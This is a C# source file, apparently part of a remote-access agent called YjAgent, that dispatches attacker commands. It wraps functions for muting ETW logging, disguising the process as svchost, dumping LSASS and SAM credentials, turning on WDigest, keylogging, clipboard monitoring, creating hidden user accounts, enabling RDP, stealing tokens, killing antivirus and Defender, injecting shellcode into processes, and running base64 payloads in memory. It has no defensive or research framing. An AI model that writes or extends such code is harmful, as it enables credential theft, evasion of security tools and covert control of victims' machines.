// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Executor
    {
        void CmdEtwAll(EmitFn emit)
        {
            emit(Utf8("===== ETW 全量静音 =====\n" + EvasionCred.EtwAll() + "\n"), true, 0);
        }

        void CmdPebMask(Dictionary<string, object> args, EmitFn emit)
        {
            string c = SArg(args, "cmd", "");
            string p = SArg(args, "path", "");
            if (c.Length == 0 && p.Length == 0)
            {
                // 默认伪装成 svchost：最不显眼，系统里有几十个同名进程。
                // 注意 CommandLine 的 UNICODE_STRING 缓冲区是运行时按真实命令行
                // 分配的，长度上限通常只有几十字符，所以默认值要短
                // 超长会被 PebMask 拒绝（这是保护，不是 bug）。
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                c = Path.Combine(sys, "svchost.exe") + " -k netsvcs";
                p = Path.Combine(sys, "svchost.exe");
            }
            emit(Utf8("===== PEB 伪装 =====\n" + EvasionCred.PebMask(c, p) + "\n"), true, 0);
        }

        void CmdLsassDump(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(EvasionCred.LsassDump(SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdSamDump(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(EvasionCred.SamDump(SArg(args, "dir", "")) + "\n"), true, 0);
        }

        void CmdWdigest(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "on").ToLowerInvariant();
            emit(Utf8(EvasionCred.Wdigest(a != "off") + "\n"), true, 0);
        }

        void CmdKeylog(Dictionary<string, object> args, EmitFn emit)
        {
            int sec = IArg(args, "seconds", 60);
            emit(Utf8(EvasionCred.Keylog(sec, SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdClipMon(Dictionary<string, object> args, EmitFn emit)
        {
            int sec = IArg(args, "seconds", 60);
            emit(Utf8(EvasionCred.ClipMon(sec, SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdAddUser(Dictionary<string, object> args, EmitFn emit)
        {
            string u = SArg(args, "user", "");
            string p = SArg(args, "pass", "");
            bool hide = BArg(args, "hide", true);
            emit(Utf8(EvasionCred.AddUser(u, p, hide) + "\n"), true, 0);
        }

        void CmdDelUser(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(EvasionCred.DelUser(SArg(args, "user", "")) + "\n"), true, 0);
        }

        void CmdRdp(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "on").ToLowerInvariant();
            emit(Utf8(EvasionCred.Rdp(a != "off") + "\n"), true, 0);
        }

        void CmdStealToken(Dictionary<string, object> args, EmitFn emit)
        {
            int pid = IArg(args, "pid", 0);
            emit(Utf8(EvasionCred.StealToken(pid, SArg(args, "cmd", "")) + "\n"), true, 0);
        }

        void CmdPrivs(EmitFn emit)
        {
            emit(Utf8(EvasionCred.PrivAll() + "\n"), true, 0);
        }

        void CmdAvScan(EmitFn emit)
        {
            emit(Utf8(EvasionCred.AvScan() + "\n"), true, 0);
        }

        void CmdAvKill(Dictionary<string, object> args, EmitFn emit)
        {
            bool dry = BArg(args, "dry", false);
            emit(Utf8(EvasionCred.AvKill(dry) + "\n"), true, 0);
        }

        void CmdDefenderKill(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "kill").ToLowerInvariant();
            emit(Utf8(EvasionCred.DefenderKill(a == "restore") + "\n"), true, 0);
        }

        // ============================================ 对抗层第四批封装 ==
        // 同样是薄壳，真正的实现在 YjEvasion4 里。

        void CmdY1(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "off").ToLowerInvariant();
            emit(Utf8(EvasionForensics.Y1(a == "on" || a == "restore") + "\n"), true, 0);
        }

        void CmdY2(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "off").ToLowerInvariant();
            emit(Utf8(EvasionForensics.Y2(a == "on" || a == "restore") + "\n"), true, 0);
        }

        void CmdY3(Dictionary<string, object> args, EmitFn emit)
        {
            int pid = IArg(args, "pid", 0);
            string dll = SArg(args, "dll", "");
            string sc = SArg(args, "sc", "");
            string mode = SArg(args, "mode", "thread").ToLowerInvariant();
            string host = SArg(args, "host", "");
            emit(Utf8(EvasionForensics.Y3(pid, dll, sc, mode, host) + "\n"), true, 0);
        }

        void CmdY4(Dictionary<string, object> args, EmitFn emit)
        {
            string t = SArg(args, "target", "").ToLowerInvariant();
            emit(Utf8(EvasionForensics.Y4(t) + "\n"), true, 0);
        }

        void CmdY5(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "status").ToLowerInvariant();
            emit(Utf8(EvasionForensics.Y5(a) + "\n"), true, 0);
        }

        // ============================================ 对抗层第五批封装 ==

        void CmdZ1(Dictionary<string, object> args, EmitFn emit)
        {
            string b64 = SArg(args, "b64", "");
            if (b64.Length == 0) b64 = SArg(args, "path", "");
            if (b64.Length > 0 && !IsBase64ish(b64))
            {
                // 传的是文件路径 → 读盘后转 base64
                try { b64 = Convert.ToBase64String(File.ReadAllBytes(b64)); }
                catch (Exception ex)
                {
                    emit(Utf8("[FAIL] 读文件失败: " + ex.Message + "\n"), true, 3);
                    return;
                }
            }
            string av = SArg(args, "args", "");
            bool run = BArg(args, "run", true);
            emit(Utf8(EvasionMemory.M1(b64, av, run) + "\n"), true, 0);
        }

        static bool IsBase64ish(string s)
        {
            if (s.Length < 16) return false;
            foreach (char c in s)
            {
                bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')
                       || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=';
                if (!ok) return false;
            }
            return true;
        }

        void CmdZ2(Dictionary<string, object> args, EmitFn emit)
        {
            string b64 = SArg(args, "b64", "");
            if (b64.Length == 0) b64 = SArg(args, "path", "");
            if (b64.Length > 0 && !IsBase64ish(b64))
            {
                try { b64 = Convert.ToBase64String(File.ReadAllBytes(b64)); }
                catch (Exception ex)
                {
                    emit(Utf8("[FAIL] 读文件失败: " + ex.Message + "\n"), true, 3);
                    return;
                }
            }
            string host = SArg(args, "host", "");
            string av = SArg(args, "args", "");
            int wm = IArg(args, "wait", 4000);
            emit(Utf8(EvasionMemory.M2(b64, host, av, wm) + "\n"), true, 0);
        }

        void CmdZ3(Dictionary<string, object> args, EmitFn emit)
        {
            string s = SArg(args, "script", "");
            if (s.Length == 0) s = SArg(args, "cmd", "");
            int t = IArg(args, "timeout", 0);
            emit(Utf8(EvasionMemory.M3(s, t) + "\n"), true, 0);
        }

        void CmdZ4(Dictionary<string, object> args, EmitFn emit)
        {
            string b = SArg(args, "browser", "all").ToLowerInvariant();
            bool su = BArg(args, "user", true);
            emit(Utf8(EvasionMemory.M4(b, su) + "\n"), true, 0);
        }

        void CmdZ5(Dictionary<string, object> args, EmitFn emit)
        {
            string sc = SArg(args, "sc", "");
            int w = IArg(args, "wait", 3000);
            emit(Utf8(EvasionMemory.M5(sc, w) + "\n"), true, 0);
        }

        /// <summary>忽略大小写的列表成员判断（避免重复删同一个文件）。</summary>
    }
}
